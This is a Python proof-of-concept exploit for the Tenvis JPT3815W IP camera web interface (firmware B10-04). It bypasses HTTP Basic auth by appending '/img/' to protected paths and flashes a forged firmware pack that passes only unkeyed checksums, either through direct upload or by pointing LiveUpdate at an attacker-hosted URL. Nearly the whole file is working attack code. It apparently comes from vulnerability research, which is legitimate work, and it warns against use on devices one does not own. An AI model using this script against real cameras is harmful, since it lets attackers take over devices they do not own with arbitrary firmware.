#!/usr/bin/env python3
"""Unauthenticated firmware upgrade PoC for the Tenvis JPT3815W web interface (firmware B10-04).

    python3 http_poc.py --target <ip:port> upload --pack forged_ok.bin   # web upload form, no credentials
    python3 http_poc.py --target <ip:port> live --url http://host[:port]/forged_ok.bin   # LiveUpdate

Why it works (bin/goahead):
  * websSecurityHandler() (0x41d440) enforces HTTP Basic auth for every URL, but returns "allow"
    first when esndt_AccessNOLimit() (0x45e050) finds one of the substrings ".exe", "img/", ".txt",
    "checkddns.cgi" anywhere in the URL.  Appending "/img/" to any protected path skips the login,
    while GoAhead still dispatches the request: the form name is cut at the third "/"
    (/goform/mysys_upgrade_proc/img/ -> form "mysys_upgrade_proc") and CGI handlers are matched by
    prefix (/upgrade_status.cgi/img/?op=... -> handler "upgrade_status.cgi", query string kept).
  * The upgrade pack is only checked with unkeyed checksums ("IPCM" magic, IRDA CRC16 over the pack
    with expected value 0, uImage CRC32s), so a forged pack with a recomputed CRC16 is flashed.

DO NOT run this against a device you do not own: a successful run re-flashes the device.
"""
import argparse, hashlib, re, socket, sys, time

BYPASS = '/img/'           # substring whitelisted by esndt_AccessNOLimit()
FORM = '/goform/mysys_upgrade_proc'
CGI = '/upgrade_status.cgi'


class Target:
    """Sends the requests and keeps a transcript (request line + everything the device answered)."""

    def __init__(self, host, port, ua='poc', timeout=20, log=None, connect=None):
        self.host, self.port, self.ua, self.timeout = host, port, ua, timeout
        self.connect = connect or host              # address the sockets go to (Host header = host)
        self.log = log or (lambda s: print(s, flush=True))
        self.steps = []

    def request(self, title, method, path, body=b'', ctype=None, timeout=None, keep=800):
        head = '%s %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n' % (method, path, self.host, self.ua)
        if body:
            head += 'Content-Length: %d\r\n' % len(body)
        if ctype:
            head += 'Content-Type: %s\r\n' % ctype
        head += 'Connection: close\r\n\r\n'
        out, err = b'', ''
        try:
            s = socket.create_connection((self.connect, self.port), timeout=timeout or self.timeout)
            s.settimeout(timeout or self.timeout)
            s.sendall(head.encode())
            if body:
                s.sendall(body)
            while len(out) < 400000:
                chunk = s.recv(65536)
                if not chunk:
                    break
                out += chunk
            s.close()
        except (OSError, socket.timeout) as e:
            err = '%s: %s' % (type(e).__name__, e)
        end = out.find(b'\r\n\r\n')
        hdr, rest = (out[:end + 4], out[end + 4:]) if end >= 0 else (out, b'')
        shown = hdr + rest[:keep] + (b'\n... [%d body bytes total]' % len(rest) if len(rest) > keep else b'')
        text = shown.decode('latin1').replace('\r\n', '\n')
        stamp = time.strftime('%H:%M:%S')
        self.log('\n[%s] ### %s' % (stamp, title))
        self.log('[%s] $ %s %s HTTP/1.1  (Content-Length: %d)' % (stamp, method, path, len(body)))
        for line in text.split('\n'):
            self.log('[%s] %s' % (stamp, line))
        if err:
            self.log('[%s] [client] %s' % (stamp, err))
        code = int(out[9:12]) if out[:7] == b'HTTP/1.' and out[9:12].isdigit() else None
        self.steps.append(dict(title=title, method=method, path=path, code=code, body_len=len(body), response=text))
        return out, code

    def get(self, path, title=None, **kw):
        return self.request(title or 'GET %s' % path, 'GET', path, **kw)

    def post_pack(self, path, pack, name='firmware.bin', title=None, timeout=120):
        b = '----PoCBoundary'
        body = ('--%s\r\nContent-Disposition: form-data; name="filename"; filename="%s"\r\n'
                'Content-Type: application/octet-stream\r\n\r\n' % (b, name)).encode() + pack + \
               ('\r\n--%s--\r\n' % b).encode()
        title = title or 'POST %s  <multipart, file field "filename" = %s (%d bytes, md5 %s)>' % (
            path, name, len(pack), hashlib.md5(pack).hexdigest())
        return self.request(title, 'POST', path, body, 'multipart/form-data; boundary=%s' % b, timeout=timeout)

    def status(self, bypass=True, title=None):
        path = CGI + (BYPASS if bypass else '')
        out, code = self.get(path, title=title or 'GET %s  (upgrade status page)' % path, keep=400)
        m = re.search(rb"upg_status=(\d+);", out)
        n = re.search(rb"upg_msg='(.*?)';", out)
        return (int(m.group(1)) if m else None, n.group(1).decode('latin1') if n else '', out, code)

    def wait_status(self, finals, limit=90, every=3):
        t0, st = time.monotonic(), None
        while time.monotonic() - t0 < limit:
            time.sleep(every)
            st = self.status()
            if st[0] in finals:
                break
        return st


def run_upload(t, pack, bad=None):
    ok, bad = pack, bad
    t.get('/', 'GET /  (no credentials)')
    t.get(CGI, 'GET %s  (no credentials: protected upgrade status CGI)' % CGI)
    t.status(title='GET %s%s  (no credentials: same CGI behind the auth whitelist substring)' % (CGI, BYPASS))
    t.post_pack(FORM, ok, title='POST %s  <multipart, forged_ok.bin %d bytes, md5 %s; no credentials>'
                % (FORM, len(ok), hashlib.md5(ok).hexdigest()))
    time.sleep(6)
    t.status(title='status after the protected POST')
    if bad:
        t.post_pack(FORM + BYPASS, bad, title='POST %s%s  <multipart, forged_bad.bin (stale CRC16) %d bytes; no credentials>'
                    % (FORM, BYPASS, len(bad)))
        time.sleep(10)
        t.status(title='status after the pack with the stale CRC16 (negative control)')
    t.post_pack(FORM + BYPASS, ok, title='POST %s%s  <multipart, forged_ok.bin %d bytes, md5 %s; no credentials>'
                % (FORM, BYPASS, len(ok), hashlib.md5(ok).hexdigest()))
    return t.wait_status((6, 1, 2))


def run_live(t, url, bad_url=None):
    t.get('/', 'GET /  (no credentials)')
    t.get(CGI + '?op=set_upgurl&upgurl=' + url, title='GET %s?op=set_upgurl  (no credentials: protected path)' % CGI)
    t.status(title='GET %s%s  (no credentials)' % (CGI, BYPASS))
    t.get(CGI + BYPASS + '?op=set_upgurl&upgurl=' + url,
          title='GET %s%s?op=set_upgurl&upgurl=<attacker URL>  (no credentials)' % (CGI, BYPASS))
    t.status(title='status page again (upg_live=1: upgrade source now the attacker URL)')
    if bad_url:
        t.get(CGI + BYPASS + '?op=live_upg&pk=' + bad_url,
              title='GET %s%s?op=live_upg&pk=<attacker URL, forged_bad.bin>  (no credentials)' % (CGI, BYPASS))
        time.sleep(12)
        t.status(title='status after the pack with the stale CRC16 (negative control)')
    t.get(CGI + BYPASS + '?op=live_upg&pk=' + url,
          title='GET %s%s?op=live_upg&pk=<attacker URL, forged_ok.bin>  (no credentials)' % (CGI, BYPASS))
    return t.wait_status((6, 1, 2))


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--target', required=True, help='ip:port of the web interface')
    ap.add_argument('mode', choices=['upload', 'live'])
    ap.add_argument('--pack', help='upload: forged pack file')
    ap.add_argument('--url', help='live: http://host[:port]/pack served by the attacker')
    a = ap.parse_args()
    host, port = a.target.rsplit(':', 1)
    t = Target(host, int(port))
    if a.mode == 'upload':
        st = run_upload(t, open(a.pack, 'rb').read())
    else:
        st = run_live(t, a.url)
    print('\nfinal upg_status=%s upg_msg=%r  (1 = update error, 6 = "Update done, reboot")' % (st[0], st[1]))
    return 0


if __name__ == '__main__':
    sys.exit(main())
